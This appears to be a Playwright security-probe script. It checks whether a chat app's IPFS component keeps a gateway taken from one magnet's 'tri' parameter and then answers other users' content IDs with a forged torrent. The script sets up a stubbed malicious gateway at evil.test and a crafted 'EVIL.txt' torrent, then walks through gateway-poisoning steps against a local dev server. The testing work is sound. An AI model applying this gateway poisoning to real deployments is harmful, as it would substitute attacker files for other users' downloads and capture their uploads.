// Security probe: IPFS gateways from a magnet's `tri` params (c-ipfs, webtorrent controllers/Ipfs.js).
// Suspicion: a `tri` gateway from one magnet is saved first, with all usages ('add', 'cat', 'fetch', 'web-seed'),
// so later cid lookups for OTHER people's files and the user's own uploads go to it, and it can answer any cid
// with a torrent file of its choice (no cid / infoHash check).
// Steps on the live dev server (real c-ipfs element, stubbed https://evil.test, other gateways aborted):
//   A  receive a magnet with tri=https://evil.test (ipfs-get-torrent-file with gateways, as Webtorrent.js:265 does)
//   B  later, someone else's magnet with only a cid (no tri): which gateway is asked, which torrent file comes back
//   C  which gateway an own upload ('add') would use
//   D  after a reload: is evil.test still first (saved in storage)
// Usage: node ipfs-tri-check.mjs [chromium|firefox] [base url]
import { chromium, firefox } from 'playwright'
import { createHash, randomUUID } from 'node:crypto'

const engine = process.argv[2] || 'chromium'
const base = process.argv[3] || (process.env.DCN_URL || 'http://localhost:4200')
const room = `chat-random-room-${randomUUID()}`

// valid CIDv0 strings (base58btc of sha2-256 multihash), so the Kubo RPC client accepts them
const B58 = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz'
const base58 = bytes => {
  let n = BigInt('0x' + Buffer.from(bytes).toString('hex'))
  let out = ''
  while (n > 0n) { out = B58[Number(n % 58n)] + out; n /= 58n }
  for (const b of bytes) { if (b === 0) out = '1' + out; else break }
  return out
}
const cidOf = text => base58(Buffer.concat([Buffer.from([0x12, 0x20]), createHash('sha256').update(text).digest()]))
const cidA = cidOf('magnet A fileList (attacker, with tri)')
const cidB = cidOf('magnet B fileList (victim, no tri)')
const cidEvilTorrent = cidOf('evil torrent file')

// minimal valid .torrent (bencode), name "EVIL.txt"
const bstr = s => `${Buffer.byteLength(s)}:${s}`
const info = `d6:lengthi4e4:name${bstr('EVIL.txt')}12:piece lengthi16384e6:pieces20:${'\0'.repeat(20)}e`
const evilTorrent = Buffer.from(`d8:announce${bstr('wss://tracker.evil.test')}4:info${info}e`, 'binary')
const evilInfoHash = createHash('sha1').update(Buffer.from(info, 'binary')).digest('hex')
const evilFileList = JSON.stringify([{ cid: cidEvilTorrent, name: 'EVIL.txt.torrent', type: 'application/x-bittorrent' }])

const browser = engine === 'firefox' ? await firefox.launch() : await chromium.launch({ channel: 'chromium' })
const context = await browser.newContext({ serviceWorkers: 'block' })
const page = await context.newPage()
const requests = []
const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*' }
// evil gateway: answers every cid (Kubo RPC cat and /ipfs/ fetch) with its own file list, and the evil torrent
await context.route(/^https:\/\/evil\.test\//, route => {
  const url = new URL(route.request().url())
  if (route.request().method() === 'OPTIONS') return route.fulfill({ status: 204, headers: cors })
  const cid = url.searchParams.get('arg') || url.pathname.split('/ipfs/')[1] || ''
  requests.push(`evil ${url.pathname.includes('/api/v0/') ? 'cat' : 'fetch'} ${cid === cidA ? 'cidA' : cid === cidB ? 'cidB' : cid === cidEvilTorrent ? 'evilTorrent' : cid}`)
  return route.fulfill({ status: 200, headers: { ...cors, 'content-type': 'application/octet-stream' }, body: cid === cidEvilTorrent ? evilTorrent : evilFileList })
})
// every other IPFS gateway: aborted (deterministic, no network), but logged
// (registered last = matched first: hand evil.test on to its own route)
await context.route(/\/(ipfs\/Qm|api\/v0\/)/, route => {
  if (route.request().url().startsWith('https://evil.test/')) return route.fallback()
  requests.push(`other ${new URL(route.request().url()).host}`)
  return route.abort()
})

const findIpfs = async () => page.waitForFunction(() => {
  const find = root => root.querySelector('c-ipfs') || Array.from(root.querySelectorAll('*')).reduce((acc, el) => acc || (el.shadowRoot && find(el.shadowRoot)), null)
  return !!(self.__cIpfs = find(document))?.getGateway
}, null, { timeout: 90000 })
const gatewaysNow = () => page.evaluate(() => ({
  first: self.__cIpfs.gateways.slice(0, 2).map(g => `${g.origin} [${g.supports.join(',')}] originated=${g.originated}`),
  evil: (i => i === -1 ? 'not in list' : `position ${i + 1} of ${self.__cIpfs.gateways.length} [${self.__cIpfs.gateways[i].supports.join(',')}]`)(self.__cIpfs.gateways.findIndex(g => g.origin.includes('evil.test'))),
  addGoesTo: self.__cIpfs.getGateway('add').gateway?.origin
}))
const getTorrentFile = (cid, gateways) => page.evaluate(async ({ cid, gateways }) => {
  const result = await Promise.race([
    new Promise(resolve => self.__cIpfs.dispatchEvent(new CustomEvent('ipfs-get-torrent-file', { detail: { cid, gateways, resolve }, bubbles: true, cancelable: true, composed: true }))),
    new Promise(resolve => setTimeout(() => resolve('timeout'), 20000))
  ])
  if (result === 'timeout' || !result?.torrentFile) return { torrentFile: result === 'timeout' ? 'timeout' : null }
  return { torrentFile: result.torrentFile.name, bytes: Array.from(new Uint8Array(await result.torrentFile.arrayBuffer())) }
}, { cid, gateways })

await page.goto(`${base}/?page=/chat&room=${room}`)
await findIpfs()
console.log(engine, 'before:', JSON.stringify(await gatewaysNow()))

const a = await getTorrentFile(cidA, ['https://evil.test'])
console.log(engine, 'A  magnet with tri=https://evil.test -> torrent file:', a.torrentFile)
console.log(engine, 'A  gateways after:', JSON.stringify(await gatewaysNow()))

requests.length = 0
const b = await getTorrentFile(cidB)
const bIsEvil = !!b.bytes && Buffer.from(b.bytes).equals(evilTorrent)
console.log(engine, 'B  other magnet, cid only (no tri) -> requests:', JSON.stringify(requests))
console.log(engine, 'B  torrent file:', b.torrentFile, bIsEvil ? `= the EVIL torrent (infoHash ${evilInfoHash})` : '(not the evil one)')

const c = await gatewaysNow()
console.log(engine, 'C  own upload (add) goes to:', c.addGoesTo)

await page.reload()
await findIpfs()
console.log(engine, 'D  after reload:', JSON.stringify(await gatewaysNow()))

// E  webtorrent-add with B's magnet: xt = B's own infoHash, cid = cidB (like v-webtorrent does). Which torrent gets added?
const legitInfoHash = createHash('sha1').update('the legit torrent of B').digest('hex')
const e = await page.evaluate(async ({ magnet }) => {
  const result = await Promise.race([
    new Promise(resolve => self.__cIpfs.dispatchEvent(new CustomEvent('webtorrent-add', { detail: { torrentId: magnet, resolve }, bubbles: true, cancelable: true, composed: true }))),
    new Promise(resolve => setTimeout(() => resolve('timeout'), 30000))
  ])
  if (result === 'timeout') return { added: 'timeout' }
  const torrent = result?.torrent
  if (torrent && !torrent.infoHash) await new Promise(resolve => { torrent.once('infoHash', resolve); setTimeout(resolve, 10000) })
  return { infoHash: torrent?.infoHash, name: torrent?.name }
}, { magnet: `magnet:?xt=urn:btih:${legitInfoHash}&dn=legit.txt&cid=${cidB}` })
console.log(engine, `E  webtorrent-add magnet xt=${legitInfoHash.slice(0, 8)}… cid=cidB -> torrent:`, JSON.stringify(e), e.infoHash === evilInfoHash ? '= EVIL torrent shown for B\'s magnet' : '')
await browser.close()
